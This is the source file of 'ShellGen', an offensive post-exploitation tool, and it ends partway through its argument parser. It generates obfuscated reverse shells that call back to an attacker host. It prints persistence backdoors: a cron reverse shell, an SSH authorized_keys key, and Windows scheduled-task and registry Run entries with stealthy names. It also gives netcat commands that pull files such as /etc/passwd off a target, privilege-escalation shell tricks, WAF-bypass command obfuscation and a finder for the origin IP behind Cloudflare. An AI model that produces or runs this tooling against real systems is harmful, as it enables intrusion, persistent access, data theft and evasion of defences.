import sys
import os
sys.path.append(os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

# main/shellgen_main.py
import argparse
import subprocess
import re
import ipaddress
import shutil
import colorama
import base64
import random
import string
import dns.resolver

# Use relative imports since this file is part of the 'main' package
from utils.generators import *
from utils.encoder import encode_shell, ENCODING_METHODS
from utils.obfuscate import obfuscate_shell
from colorama import Fore, Style

# --- Data Map ---
# This map connects the string name of a payload to its generator function
shell_map = {
    "bash": generate_bash, "python": generate_python, "nc": generate_nc,
    "php": generate_php, "powershell": generate_powershell,
    "ruby": generate_ruby, "perl": generate_perl
}

# --- Color Scheme ---
C_TITLE = Fore.YELLOW + Style.BRIGHT
C_MENU = Fore.CYAN
C_SUCCESS = Fore.GREEN + Style.BRIGHT
C_ERROR = Fore.RED + Style.BRIGHT
C_INFO = Fore.BLUE + Style.BRIGHT
C_CMD = Fore.WHITE + Style.BRIGHT
C_RESET = Style.RESET_ALL

logo = fr"""
 (         )         (      (
 )\ )   ( /(         )\ )   )\ )
(()/(   )\())  (    (()/(  (()/(
 /(_)) ((_)\   )\    /(_))  /(_))
(_))    _((_) ((_)  (_))   (_))
/ __|  | || | | __| | |    | |
\__ \  | __ | | _|  | |__  | |__
|___/  |_||_| |___| |____| |____|


       ShellGen - Reverse Shell Generator
           Version: 1.0.0
           Author: Agz4roth
    https://github.com/agz4roth
    """
def display_info():
    """Prints the application logo."""
    print(logo)

# --- Feature Functions ---

def interactive_shell_generation():
    """Guides the user step-by-step to generate a shell."""
    print(f"\n{C_TITLE}--- Interactive Shell Generation ---{C_RESET}")
    
    # 1. Get Payload
    print("\nAvailable Payloads: " + ", ".join(shell_map.keys()))
    while True:
        payload = input(f"{C_MENU}Enter payload type: {C_RESET}").strip().lower()
        if payload in shell_map:
            break
        print(f"{C_ERROR}[!] Invalid payload. Please choose from the list above.{C_RESET}")
    
    # 2. Get LHOST
    while True:
        lhost = input(f"{C_MENU}Enter LHOST (your IP): {C_RESET}").strip()
        try:
            ip_obj = ipaddress.ip_address(lhost)
            break
        except ValueError:
            print(f"{C_ERROR}[!] Invalid IP address format. Please enter a valid IP address.{C_RESET}")

    # 3. Get LPORT
    while True:
        lport_str = input(f"{C_MENU}Enter LPORT (your port): {C_RESET}").strip()
        try:
            lport = int(lport_str)
            if 1 <= lport <= 65535:
                break
            else:
                print(f"{C_ERROR}[!] Port must be between 1 and 65535.{C_RESET}")
        except ValueError:
            print(f"{C_ERROR}[!] Invalid port. Please enter a number.{C_RESET}")
            
    # 4. Get Encoding
    print("\nAvailable Encodings: " + ", ".join(ENCODING_METHODS))
    while True:
        encoding = input(f"{C_MENU}Enter encoding type (default: {ENCODING_METHODS[0]}): {C_RESET}").strip().lower() or ENCODING_METHODS[0]
        if encoding in ENCODING_METHODS:
            break
        print(f"{C_ERROR}[!] Invalid encoding. Please choose from the list.{C_RESET}")

    # 5. Get Obfuscation
    while True:
        obfuscate_choice = input(f"{C_MENU}Obfuscate shell? (y/n): {C_RESET}").strip().lower()
        if obfuscate_choice in ['y', 'n']:
            obfuscate = (obfuscate_choice == 'y')
            break
        print(f"{C_ERROR}[!] Please enter 'y' or 'n'.{C_RESET}")
        
    print(f"{C_SUCCESS}\n[+]{C_RESET} Generating shell...")
    
    # Determine language for encoder/obfuscator
    if payload == "powershell":
        lang = "powershell"
    elif payload == "python":
        lang = "python"
    else: 
        lang = "bash"

    shell = shell_map[payload](lhost, lport)
    if obfuscate:
        shell = obfuscate_shell(shell, lang)
    encoded_shell = encode_shell(shell, encoding, lang)
    
    print("\n" + "="*50)
    print(f"{C_SUCCESS}--- Generated Shell ---{C_RESET}")
    print(encoded_shell)
    print("="*50)

    print(f"{C_SUCCESS}\n--- Listener Command ---{C_RESET}")
    print(f"{C_MENU}To catch the connection, run one of these on your machine:{C_RESET}")
    print(f"  $ nc -lvnp {lport}")
    print(f"{C_MENU}For a better experience (with command history):{C_RESET}")
    print(f"  $ rlwrap nc -lvnp {lport}")
    print("="*50 + "\n")
    input(f"{C_TITLE}Press Enter to return to the main menu...{C_RESET}")

def tty_upgrade_guide():
    """Generates a personalized, step-by-step guide for upgrading a simple shell to a full TTY."""
    if sys.platform == 'win32':
        print("\n[!] TTY shell upgrade is a feature for Linux/macOS terminals.")
        print("[!] This guide is not applicable for Windows CMD/PowerShell.")
        input("\nPress Enter to return to the main menu...")
        return

    print("\n" + "="*60)
    print("--- Fully Interactive TTY Upgrade Helper ---")
    print("This guide will help you upgrade your simple shell to a full TTY.")
    print("Commands are personalized for your current terminal settings.")
    print("="*60)
    
    try:
        term = os.environ.get('TERM', 'xterm-256color')
        stty_output = subprocess.check_output(['stty', '-a'], text=True, stderr=subprocess.DEVNULL)
        rows_match = re.search(r'rows (\d+);', stty_output)
        cols_match = re.search(r'columns (\d+);', stty_output)
        rows = rows_match.group(1) if rows_match else '24'
        cols = cols_match.group(1) if cols_match else '80'
    except (FileNotFoundError, subprocess.CalledProcessError):
        print("\n[!] Could not execute 'stty'. Using default values.")
        term, rows, cols = 'xterm-256color', '24', '80'

    print("\n[ STEP 1: Spawn a PTY on the Target Machine ]")
    print("Run one of the following commands INSIDE your reverse shell:")
    print("   $ python3 -c 'import pty; pty.spawn(\"/bin/bash\")'")
    print("   $ python -c 'import pty; pty.spawn(\"/bin/bash\")'")
    print("   $ script /dev/null -c bash")
    print("\n[ STEP 2: Background the Shell ]")
    print("On YOUR OWN machine (not in the shell), press this key combination:")
    print("   $ Ctrl-Z")
    print("\n[ STEP 3: Prepare Your Local Terminal ]")
    print("On YOUR OWN machine, run this exact command. It will seem like nothing happened.")
    print("   $ stty raw -echo")
    print("\n[ STEP 4: Foreground and Reset ]")
    print("First, bring the shell back to the foreground on YOUR machine:")
    print("   $ fg")
    print("\nYour terminal might look messy. Now, INSIDE the reverse shell, type this and press Enter:")
    print("   $ reset")
    print("\n[ STEP 5: Set Correct Terminal Size and Type ]")
    print("INSIDE the reverse shell, run these commands (customized for you):")
    print(f"   $ export SHELL=bash")
    print(f"   $ export TERM={term}")
    print(f"   $ stty rows {rows} columns {cols}")
    print("\n[ STEP 6: Final Touches (Optional but Recommended) ]")
    print("For the best experience, run these INSIDE the reverse shell:")
    print("   $ export PS1='[\\u@\\h \\W]\\$ '")
    print("   $ reset")
    print("\nCongratulations! You should now have a fully interactive TTY shell.")
    print("="*60)
    input("\nPress Enter to return to the main menu...")

def cron_job_persistence():
    """Generates a cron job one-liner for persistence on Linux."""
    print("\n--- Cron Job Persistence (Linux) ---")
    lhost = input("Enter LHOST for the cron payload: ").strip()
    lport = input("Enter LPORT for the cron payload: ").strip()
    payload = generate_bash(lhost, lport)
    command = f'(crontab -l 2>/dev/null; echo "*/5 * * * * {payload}") | crontab -'
    print("\n[+] Run this command inside the target shell:")
    print("="*70)
    print(command)
    print("="*70)
    print("\nThis attempts to send a shell to you every 5 minutes.")
    input("\nPress Enter to return...")

def ssh_key_persistence():
    """Generates an SSH key and provides the command to install it on the target."""
    print("\n--- SSH Key Persistence (Linux) ---")
    if not shutil.which("ssh-keygen"):
        print("\n[!] 'ssh-keygen' command not found on your system. This feature is unavailable.")
        input("\nPress Enter to return...")
        return

    key_dir = os.path.expanduser("~/.ssh")
    key_name = "shellgen_key"
    key_path = os.path.join(key_dir, key_name)
    os.makedirs(key_dir, exist_ok=True)
    
    if os.path.exists(key_path):
        overwrite = input(f"[?] Key already exists at {key_path}. Overwrite? (y/n): ").strip().lower()
        if overwrite != 'y':
            print("[*] Aborted.")
            input("\nPress Enter to return...")
            return
    
    print(f"[*] Generating a new 4096-bit SSH key at {key_path}...")
    try:
        subprocess.run(
            ['ssh-keygen', '-t', 'rsa', '-b', '4096', '-f', key_path, '-N', ''],
            check=True, capture_output=True, text=True
        )
        print("[+] Key generated successfully.")
    except subprocess.CalledProcessError as e:
        print(f"\n[!] Error generating key: {e.stderr}")
        input("\nPress Enter to return...")
        return
        
    with open(f"{key_path}.pub", "r") as f:
        pub_key = f.read().strip()
    
    command = f'mkdir -p ~/.ssh && echo "{pub_key}" >> ~/.ssh/authorized_keys && chmod 700 ~/.ssh && chmod 600 ~/.ssh/authorized_keys'
    
    print("\n[+] Run the following command inside the target shell:")
    print("="*70)
    print(command)
    print("="*70)
    
    print("\n[+] After running the command, you can connect anytime using:")
    print(f"   $ ssh -i {key_path} user@target_ip")
    input("\nPress Enter to return...")

def scheduled_task_persistence():
    """Generates a schtasks command for Windows persistence."""
    print("\n--- Windows Persistence: Scheduled Task ---")
    print("This method creates a task that runs your payload automatically.")
    payload_path = input("Enter the full path to your payload on the target (e.g., C:\\Users\\Public\\rev.exe): ").strip()
    task_name = input("Enter a stealthy name for the task (e.g., 'OneDrive Sync'): ").strip()
    
    command = f'schtasks /create /sc onlogon /tn "{task_name}" /tr "{payload_path}" /ru "System" /f'
    print("\n[+] Run this command inside the target's CMD or PowerShell shell:")
    print("="*70)
    print(command)
    print("="*70)
    input("\nPress Enter to return...")

def registry_key_persistence():
    """Generates a reg command to add a run key for persistence."""
    print("\n--- Windows Persistence: Registry Run Key ---")
    print("This method adds a registry key to run your payload at startup.")
    payload_path = input("Enter the full path to your payload on the target (e.g., C:\\Windows\\Temp\\update.exe): ").strip()
    key_name = input("Enter a stealthy name for the registry value (e.g., 'MicrosoftEdgeUpdate'): ").strip()
    
    command = f'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v "{key_name}" /t REG_SZ /d "{payload_path}" /f'

    print("\n[+] Run this command inside the target's CMD or PowerShell shell:")
    print("="*70)
    print(command)
    print("="*70)
    print("\nThis will execute the payload every time the current user logs in.")
    input("\nPress Enter to return...")

def windows_persistence_helper():
    """Sub-menu for Windows persistence techniques."""
    while True:
        print("\n" + "="*18 + " Windows Persistence " + "="*18)
        print("1. Scheduled Task")
        print("2. Registry Run Key")
        print("\n'q' to return to the previous menu")
        print("="*57)

        choice = input("Select a Windows persistence method: ").strip()
        if choice == '1':
            scheduled_task_persistence()
        elif choice == '2':
            registry_key_persistence()
        elif choice.lower() == 'q':
            break
        else:
            print("\n[!] Invalid choice.")

def linux_persistence_helper():
    """Sub-menu for Linux persistence techniques."""
    while True:
        print("\n" + "="*20 + " Linux Persistence " + "="*21)
        print("1. Cron Job Reverse Shell")
        print("2. SSH Key Backdoor")
        print("\n'q' to return to the previous menu")
        print("="*58)

        choice = input("Select a Linux persistence method: ").strip()
        if choice == '1':
            cron_job_persistence()
        elif choice == '2':
            ssh_key_persistence()
        elif choice.lower() == 'q':
            break
        else:
            print("\n[!] Invalid choice.")
            
def persistence_helper():
    """Displays a menu for persistence options by OS."""
    while True:
        print("\n" + "="*20 + " Persistence Menu " + "="*20)
        print("1. Linux Persistence Methods")
        print("2. Windows Persistence Methods")
        print("\n'q' to return to Main Menu")
        print("="*58)
        choice = input("Select an OS for persistence techniques: ").strip()
        if choice == '1':
            linux_persistence_helper()
        elif choice == '2':
            windows_persistence_helper()
        elif choice.lower() == 'q':
            break
        else:
            print("\n[!] Invalid choice.")

def generate_linux_enum_script():
    """Generates and saves a comprehensive Linux enumeration script."""
    script_content = """#!/bin/bash
echo "=================================================="
echo "         Linux Enumeration Script by ShellGen"
echo "=================================================="

echo -e "\\n\\n--- [ System Information ] ---\\n"
echo "[-] Kernel and OS Information:"
uname -a
echo
cat /etc/os-release
echo
echo "[-] CPU Information:"
lscpu
echo
echo "[-] Hostname:"
hostname

echo -e "\\n\\n--- [ User & Privilege Information ] ---\\n"
echo "[-] Current User:"
whoami
echo
echo "[-] User ID:"
id
echo
echo "[-] Sudo Permissions:"
sudo -l

echo -e "\\n\\n--- [ Network Information ] ---\\n"
echo "[-] Network Interfaces:"
ip a
echo
echo "[-] Active Connections (TCP/UDP):"
netstat -antup

echo -e "\\n\\n--- [ Running Processes ] ---\\n"
echo "[-] All Running Processes:"
ps aux

echo -e "\\n\\n--- [ Interesting Files & Permissions ] ---\\n"
echo "[-] SUID Binaries (may take a while):"
find / -perm -u=s -type f 2>/dev/null
echo
echo "[-] World-Writable Directories:"
find / -type d -perm -o+w 2>/dev/null

echo -e "\\n\\n--- [ Enumeration Complete ] ---\\n"
"""
    try:
        filename = "lin-enum.sh"
        with open(filename, "w") as f:
            f.write(script_content)
        print(f"\n[+] Linux enumeration script saved as '{filename}'.")
        print("[*] How to use:")
        print(f"    1. Transfer '{filename}' to the target machine.")
        print(f"    2. Make it executable: chmod +x {filename}")
        print(f"    3. Run it: ./{filename}")
    except Exception as e:
        print(f"\n[!] Error saving script: {e}")
    input("\nPress Enter to return...")

def generate_windows_enum_script():
    """Generates and saves a comprehensive Windows enumeration script."""
    script_content = """@echo off
echo ==================================================
echo         Windows Enumeration Script by ShellGen
echo ==================================================

echo.
echo.
echo --- [ System Information ] ---
echo.
echo [-] System Info:
systeminfo
echo.
echo [-] Environment Variables:
set

echo.
echo.
echo --- [ User & Privilege Information ] ---
echo.
echo [-] Current User and Privileges:
whoami /all
echo.
echo [-] All Users:
net user
echo.
echo [-] Administrator Group Members:
net localgroup administrators

echo.
echo.
echo --- [ Network Information ] ---
echo.
echo [-] Network Interfaces:
ipconfig /all
echo.
echo [-] Active Connections:
netstat -ano

echo.
echo.
echo --- [ Running Processes & Services ] ---
echo.
echo [-] Running Tasks (Verbose):
tasklist /v
echo.
echo [-] Running Services:
net start

echo.
echo.
echo --- [ Enumeration Complete ] ---
"""
    try:
        filename = "win-enum.bat"
        with open(filename, "w") as f:
            f.write(script_content)
        print(f"\n[+] Windows enumeration script saved as '{filename}'.")
        print("[*] How to use:")
        print(f"    1. Transfer '{filename}' to the target machine.")
        print(f"    2. Run it from CMD: .\\{filename}")
    except Exception as e:
        print(f"\n[!] Error saving script: {e}")
    input("\nPress Enter to return...")


def enumeration_script_generator():
    """Main menu for the enumeration script generator feature."""
    while True:
        print("\n" + "="*15 + " Enumeration Script Generator " + "="*15)
        print("1. Generate Linux Enumeration Script (.sh)")
        print("2. Generate Windows Enumeration Script (.bat)")
        print("\n'q' to return to Main Menu")
        print("="*58)
        
        choice = input("Select an OS: ").strip()
        if choice == '1':
            generate_linux_enum_script()
        elif choice == '2':
            generate_windows_enum_script()
        elif choice.lower() == 'q':
            break
        else:
            print("\n[!] Invalid choice.")

def upload_to_target_helper():
    """Generates commands for uploading a file to the target using a Python HTTP server."""
    print("\n--- [ Upload File TO Target ] ---")
    print("This method starts a web server on your machine to let the target download a file.")
    lhost = input("Enter YOUR LHOST (the IP the target will connect to): ").strip()
    port = input("Enter a port for your local HTTP server (default: 8000): ").strip() or "8000"

    print("\n" + "="*50)
    print("STEP 1: On YOUR (Attacker) Machine")
    print("="*50)
    print(f"1. Place the file you want to upload (e.g., 'file.exe') in your current directory.")
    print(f"2. Run the following command to start the web server:")
    print(f"   $ python3 -m http.server {port}")
    
    print("\n" + "="*50)
    print("STEP 2: On the TARGET (Victim) Machine")
    print("="*50)
    print("Run ONE of the following commands on the target to download the file:")
    print("\n  For Linux:")
    print(f"    $ wget http://{lhost}:{port}/filename_to_upload")
    print(f"    $ curl http://{lhost}:{port}/filename_to_upload -o filename_to_upload")
    print("\n  For Windows:")
    print(f"    $ powershell -c \"Invoke-WebRequest -Uri http://{lhost}:{port}/file.exe -OutFile file.exe\"")
    print("="*50)
    input("\nPress Enter to return...")


def download_from_target_helper():
    """Generates commands for downloading a file from the target using netcat."""
    print("\n--- [ Download File FROM Target ] ---")
    print("This method uses netcat to receive a file from the target.")
    lhost = input("Enter YOUR LHOST (the IP the target will connect to): ").strip()
    port = input("Enter a port to listen on (e.g., 9001): ").strip() or "9001"
    remote_path = input("Enter the full path of the file on the TARGET (e.g., /etc/passwd): ").strip()
    local_filename = input("Enter the name to save the file as on YOUR machine (e.g., loot.txt): ").strip() or "downloaded_file"

    print("\n" + "="*50)
    print("STEP 1: On YOUR (Attacker) Machine")
    print("="*50)
    print(f"Run this command FIRST. It will wait for the target to connect.")
    print(f"   $ nc -lvnp {port} > {local_filename}")
    
    print("\n" + "="*50)
    print("STEP 2: On the TARGET (Victim) Machine")
    print("="*50)
    print("AFTER starting your listener, run this command on the target:")
    print(f"   $ nc {lhost} {port} < {remote_path}")
    print("="*50)
    input("\nPress Enter to return...")


def file_transfer_helper():
    """Main menu for the file transfer helper feature."""
    while True:
        print("\n" + "="*20 + " File Transfer Helper " + "="*20)
        print("1. Upload file TO Target (Your PC is Server)")
        print("2. Download file FROM Target (Your PC is Client)")
        print("\n'q' to return to Main Menu")
        print("="*62)
        
        choice = input("Select a method: ").strip()
        if choice == '1':
            upload_to_target_helper()
        elif choice == '2':
            download_from_target_helper()
        elif choice.lower() == 'q':
            break
        else:
            print("\n[!] Invalid choice.")

def privesc_linux_suid():
    """Provides guidance on exploiting SUID binaries."""
    print("\n--- [Linux PrivEsc: SUID/GUID Binaries] ---")
    print("\n[+] Command to find SUID files on the target:")
    print("   $ find / -perm -u=s -type f 2>/dev/null")
    print("\n[+] WHAT TO LOOK FOR:")
    print("   Look for unusual binaries in the output like: nmap, find, nano, vim, cp, awk, etc.")
    print("\n[+] WHAT TO DO NEXT:")
    print("   If you find one, check GTFOBins for a known exploit path.")
    print("   Example: If you see '/usr/bin/find', you might get a root shell with:")
    print("   $ find . -exec /bin/sh -p \\; -quit")
    print("   Visit: https://gtfobins.github.io")
    input("\nPress Enter to return...")

def privesc_linux_sudo():
    """Provides guidance on checking sudo permissions."""
    print("\n--- [Linux PrivEsc: Sudo Permissions] ---")
    print("\n[+] Command to check your sudo rights on the target:")
    print("   $ sudo -l")
    print("\n[+] WHAT TO LOOK FOR:")
    print("   Look for '(ALL : ALL) NOPASSWD: ALL' which gives you full root access without a password.")
    print("   Also look for specific commands you can run as root that can be exploited.")
    print("\n[+] WHAT TO DO NEXT:")
    print("   If you can run a command like 'vim', 'less', 'ftp', etc. with sudo, check GTFOBins for how to turn it into a shell.")
    print("   Example: If you can run 'sudo /usr/bin/less /etc/profile', you can type '!/bin/sh' inside less to get a root shell.")
    input("\nPress Enter to return...")

def privesc_linux_kernel():
    """Provides guidance on checking for kernel exploits."""
    print("\n--- [Linux PrivEsc: Kernel Exploits] ---")
    print("\n[+] Command to get the kernel version on the target:")
    print("   $ uname -a")
    print("\n[+] WHAT TO DO NEXT:")
    print("   1. Take the kernel version (e.g., '5.4.0-77-generic') and OS name from the output.")
    print("   2. Search for it on Google or Exploit-DB: 'Linux Kernel 5.4.0 exploit privilege escalation'")
    print("   3. Find a suitable exploit, transfer it to the target, compile (if needed), and run it.")
    print("   [!] Be careful, kernel exploits can crash the system!")
    input("\nPress Enter to return...")

def linux_privesc_helper():
    """Sub-menu for Linux privilege escalation techniques."""
    while True:
        print("\n" + "="*20 + " Linux PrivEsc Helper " + "="*21)
        print("1. Check SUID/GUID Binaries")
        print("2. Check Sudo Permissions")
        print("3. Check Kernel Version for Exploits")
        print("\n'q' to return to the previous menu")
        print("="*63)
        choice = input("Select a technique: ").strip()
        if choice == '1':
            privesc_linux_suid()
        elif choice == '2':
            privesc_linux_sudo()
        elif choice == '3':
            privesc_linux_kernel()
        elif choice.lower() == 'q':
            break
        else:
            print("\n[!] Invalid choice.")

def privesc_windows_unquoted_paths():
    """Provides guidance on exploiting unquoted service paths."""
    print("\n--- [Windows PrivEsc: Unquoted Service Paths] ---")
    print("\n[+] Command to find potentially vulnerable services in CMD:")
    print('   > wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\\windows\\" | findstr /i /v """')
    print("\n[+] WHAT TO LOOK FOR:")
    print("   Look for services where the path is NOT enclosed in quotes and contains spaces.")
    print("   Example: C:\\Program Files\\Some App\\service.exe")
    print("\n[+] WHAT TO DO NEXT:")
    print("   If you find one and the directory (e.g., 'C:\\Program Files\\Some App\\') is writable by your user,")
    print("   you can place a malicious executable there. For the example above, you could place your payload at")
    print("   'C:\\Program Files\\Some.exe'. The service might execute your file instead of the legitimate one.")
    input("\nPress Enter to return...")

def privesc_windows_privs():
    """Provides guidance on checking Windows privileges."""
    print("\n--- [Windows PrivEsc: Checking Privileges] ---")
    print("\n[+] Command to check your user's privileges on the target:")
    print("   > whoami /priv")
    print("\n[+] WHAT TO LOOK FOR:")
    print("   Look for interesting privileges, especially:")
    print("   - SeImpersonatePrivilege")
    print("   - SeAssignPrimaryTokenPrivilege")
    print("   - SeBackupPrivilege")
    print("   - SeDebugPrivilege")
    print("\n[+] WHAT TO DO NEXT:")
    print("   If you have 'SeImpersonatePrivilege' or 'SeAssignPrimaryTokenPrivilege', you can likely escalate")
    print("   to SYSTEM using tools like Juicy Potato, Rotten Potato, or PrintSpoofer.")
    input("\nPress Enter to return...")

def windows_privesc_helper():
    """Sub-menu for Windows privilege escalation techniques."""
    while True:
        print("\n" + "="*18 + " Windows PrivEsc Helper " + "="*19)
        print("1. Check User Privileges (whoami /priv)")
        print("2. Find Unquoted Service Paths")
        print("\n'q' to return to the previous menu")
        print("="*60)
        choice = input("Select a technique: ").strip()
        if choice == '1':
            privesc_windows_privs()
        elif choice == '2':
            privesc_windows_unquoted_paths()
        elif choice.lower() == 'q':
            break
        else:
            print("\n[!] Invalid choice.")

def privesc_helper():
    """Main menu for the privilege escalation helper feature."""
    while True:
        print("\n" + "="*15 + " Privilege Escalation Helper " + "="*16)
        print("This feature provides commands and guidance for common PrivEsc vectors.")
        print("\n1. Linux")
        print("2. Windows")
        print("\n'q' to return to Main Menu")
        print("="*60)
        
        choice = input("Select an OS: ").strip()
        if choice == '1':
            linux_privesc_helper()
        elif choice == '2':
            windows_privesc_helper()
        elif choice.lower() == 'q':
            break
        else:
            print("\n[!] Invalid choice.")

def waf_bypass_helper():
    """Generates various obfuscated versions of a command to test for WAF bypasses."""
    print(f"\n{C_TITLE}{'='*18} WAF Bypass Techniques Helper {'='*18}{C_RESET}")
    print(f"{C_INFO}This tool takes a simple command and generates multiple obfuscated versions.")
    print(f"Use these variations to test against Web Application Firewalls (WAF).{C_RESET}")

    try:
        command = input(f"\n{C_MENU}Enter the simple command to obfuscate (e.g., whoami; ls -la): {C_RESET}").strip()
        if not command:
            print(f"{C_ERROR}[!] Command cannot be empty.{C_RESET}")
            input("\nPress Enter to return...")
            return

        print(f"\n{C_SUCCESS}[+]{C_RESET} Generating obfuscated payloads for: {C_CMD}{command}{C_RESET}")
        print("-" * 60)

        # Technique 1: Base64 Encoding
        b64_command = base64.b64encode(command.encode()).decode()
        print(f"\n{C_TITLE}[Technique 1: Base64 Encoding]{C_RESET}")
        print(f"   {C_CMD}$ echo {b64_command} | base64 -d | sh{C_RESET}")

        # Technique 2: String Concatenation with Shell Variables
        # Best for commands without spaces or special chars, so we use a simplified version
        # For a simple word like 'whoami'
        if ' ' not in command:
            var1 = command[:len(command)//2]
            var2 = command[len(command)//2:]
            print(f"\n{C_TITLE}[Technique 2: Shell Variables]{C_RESET}")
            print(f"   {C_CMD}$ a='{var1}'; b='{var2}'; $a$b{C_RESET}")

        # Technique 3: Using Command Substitution with Hex
        hex_command = command.encode().hex()
        print(f"\n{C_TITLE}[Technique 3: Hex with Command Substitution]{C_RESET}")
        print(f"   {C_CMD}$ $(echo {hex_command} | xxd -r -p){C_RESET}")
        
        # Technique 4: Using Bash Brace Expansion (for simple commands)
        if ' ' not in command and '-' not in command:
            brace_command = ",".join(list(command))
            print(f"\n{C_TITLE}[Technique 4: Bash Brace Expansion]{C_RESET}")
            print(f"   {C_CMD}$ eval $(echo {{{brace_command}}}){C_RESET}")

        # Technique 5: Inserting Comments
        if ' ' in command:
            comment_command = command.replace(' ', f" #`{random_comment()}`\n ", 1)
            print(f"\n{C_TITLE}[Technique 5: Inserting Comments]{C_RESET}")
            print(f"   {C_CMD}$ {comment_command}{C_RESET}")

        print("-" * 60)

    except Exception as e:
        print(f"{C_ERROR}[!] An error occurred: {e}{C_RESET}")
    
    input("\nPress Enter to return to the main menu...")

# We need a small helper from obfuscate.py, so let's add it here too
def random_comment():
    """Generates a random string for comments."""
    samples = ["comment", "debug", "temp", "note", "fix"]
    return random.choice(samples) + ''.join(random.choices(string.ascii_lowercase, k=random.randint(2, 5)))

def is_cloudflare_ip(ip):
    """Checks if an IP address belongs to Cloudflare's known ranges."""
    # Note: These ranges should be updated periodically from https://www.cloudflare.com/ips/
    cloudflare_ipv4_ranges = [
        '173.245.48.0/20', '103.21.244.0/22', '103.22.200.0/22',
        '103.31.4.0/22', '141.101.64.0/18', '108.162.192.0/18',
        '190.93.240.0/20', '188.114.96.0/20', '197.234.240.0/22',
        '198.41.128.0/17', '162.158.0.0/15', '104.16.0.0/13',
        '104.24.0.0/14', '172.64.0.0/13', '131.0.72.0/22'
    ]
    ip_addr = ipaddress.ip_address(ip)
    for cidr in cloudflare_ipv4_ranges:
        if ip_addr in ipaddress.ip_network(cidr):
            return True
    return False

def cloudflare_real_ip_finder():
    """Tries to find the real IP address of a domain behind Cloudflare."""
    print(f"\n{C_TITLE}{'='*16} Cloudflare Real IP Finder {'='*16}{C_RESET}")
    print(f"{C_INFO}This tool attempts to find the real IP of a domain using various techniques.{C_RESET}")
    print(f"{C_ERROR}[!] Note: Success is not guaranteed and depends on server configuration.{C_RESET}")
    
    target_domain = input(f"\n{C_MENU}Enter the target domain (e.g., example.com): {C_RESET}").strip()
    if not target_domain:
        print(f"{C_ERROR}[!] Domain cannot be empty.{C_RESET}")
        input("\nPress Enter to return...")
        return
        
    print(f"\n{C_INFO}[*] Starting analysis for: {C_CMD}{target_domain}{C_RESET}")
    
    try:
        # Initial check to see if domain is using Cloudflare
        resolver = dns.resolver.Resolver()
        initial_ips = resolver.resolve(target_domain, 'A')
        is_behind_cf = any(is_cloudflare_ip(str(ip)) for ip in initial_ips)

        if not is_behind_cf:
            print(f"\n{C_SUCCESS}[+] The domain {target_domain} does not seem to be behind Cloudflare.{C_RESET}")
            print(f"  {C_INFO}IPs found: {[str(ip) for ip in initial_ips]}{C_RESET}")
            input("\nPress Enter to return...")
            return
        
        print(f"{C_INFO}[*] Domain appears to be behind Cloudflare. Starting search...{C_RESET}")
        
        potential_ips = set()
        
        # Technique 1: Subdomain Scan
        print(f"{C_INFO}[*] Scanning common subdomains...{C_RESET}")
        subdomains = ['ftp', 'mail', 'cpanel', 'direct', 'dev', 'test', 'blog', 'webmail', 'staging', 'api', 'portal']
        for sub in subdomains:
            try:
                hostname = f"{sub}.{target_domain}"
                answers = resolver.resolve(hostname, 'A')
                for ip in answers:
                    if not is_cloudflare_ip(str(ip)):
                        print(f"{C_SUCCESS}[+] Potential IP found via subdomain '{hostname}': {C_CMD}{ip}{C_RESET}")
                        potential_ips.add(str(ip))
            except (dns.resolver.NoAnswer, dns.resolver.NXDOMAIN):
                continue
                
        # Technique 2: MX Record Scan
        print(f"\n{C_INFO}[*] Checking MX records...{C_RESET}")
        try:
            mx_records = resolver.resolve(target_domain, 'MX')
            for record in mx_records:
                mail_server = str(record.exchange).rstrip('.')
                try:
                    answers = resolver.resolve(mail_server, 'A')
                    for ip in answers:
                        if not is_cloudflare_ip(str(ip)):
                            print(f"{C_SUCCESS}[+] Potential IP found via MX record '{mail_server}': {C_CMD}{ip}{C_RESET}")
                            potential_ips.add(str(ip))
                except (dns.resolver.NoAnswer, dns.resolver.NXDOMAIN):
                    continue
        except (dns.resolver.NoAnswer, dns.resolver.NXDOMAIN):
            print(f"{C_INFO}[-] No MX records found for {target_domain}.{C_RESET}")

        print(f"\n{C_TITLE}--- Analysis Complete ---{C_RESET}")
        if potential_ips:
            print(f"{C_SUCCESS}Found {len(potential_ips)} potential origin IP(s):{C_RESET}")
            for ip in potential_ips:
                print(f"  - {C_CMD}{ip}{C_RESET}")
        else:
            print(f"{C_ERROR}[-] Could not find any potential origin IPs using these methods.{C_RESET}")
            print(f"{C_INFO}Consider using online DNS history tools like SecurityTrails for further investigation.{C_RESET}")

    except Exception as e:
        print(f"\n{C_ERROR}[!] An error occurred: {e}{C_RESET}")
        
    input("\nPress Enter to return to the main menu...")

def interactive_menu():
    """Displays the main menu and handles user input."""
    while True:
        print("\n" + "="*23 + f"{C_MENU} Main Menu {C_RESET}" + "="*24)
        print(f"{C_TITLE}1. Generate a New Shell Interactively{C_RESET}")
        print(f"{C_TITLE}2. TTY Shell Upgrade Helper{C_RESET}")
        print(f"{C_TITLE}3. Persistence / Backdoors{C_RESET}")
        print(f"{C_TITLE}4. Enumeration Script Generator{C_RESET}")
        print(f"{C_TITLE}5. File Transfer Helper{C_RESET}")
        print(f"{C_TITLE}6. Privilege Escalation Helper{C_RESET}")
        print(f"{C_TITLE}7. WAF Bypass Techniques{C_RESET}")
        print(f"{C_TITLE}8. Cloudflare Real IP Finder{C_RESET}")
        print(f"{C_TITLE}\n'q' to quit{C_RESET}")
        print("="*59)
        
        choice = input("Please enter your choice: ").strip()
        if choice == '1':
            interactive_shell_generation()
        elif choice == '2':
            tty_upgrade_guide()
        elif choice == '3':
            persistence_helper()
        elif choice == '4':
            enumeration_script_generator()
        elif choice == '5':
            file_transfer_helper()
        elif choice == '6':
            privesc_helper()
        elif choice == '7':
            waf_bypass_helper()
        elif choice == '8':
            cloudflare_real_ip_finder()
        elif choice.lower() == 'q':
            print("\nGoodbye!")
            break
        else:
            print("\n[!] Invalid choice.")


# --- Main Application Logic ---
def main():
    """Main function to handle script execution logic."""
    colorama.init(autoreset=True)

    if len(sys.argv) > 1:
        parser = argparse.ArgumentParser(description="ShellGen - Generate Reverse Shells Easily")
        parser.add_argument('--payload', required=True, choices=shell_map.keys(), help='Payload type')
        parser.add_argument('--lhost', required=True, help='Local host for reverse shell')
        parser.add_argument('--lport', required=True, type=int, help='Local port for reverse shell')
        parser.add_argument('--encode', choices=ENCODING_METHODS, default="none", help='Encoding method')
        parser.add_argument('--obfuscate', action='store_true', help='Apply obfuscation')
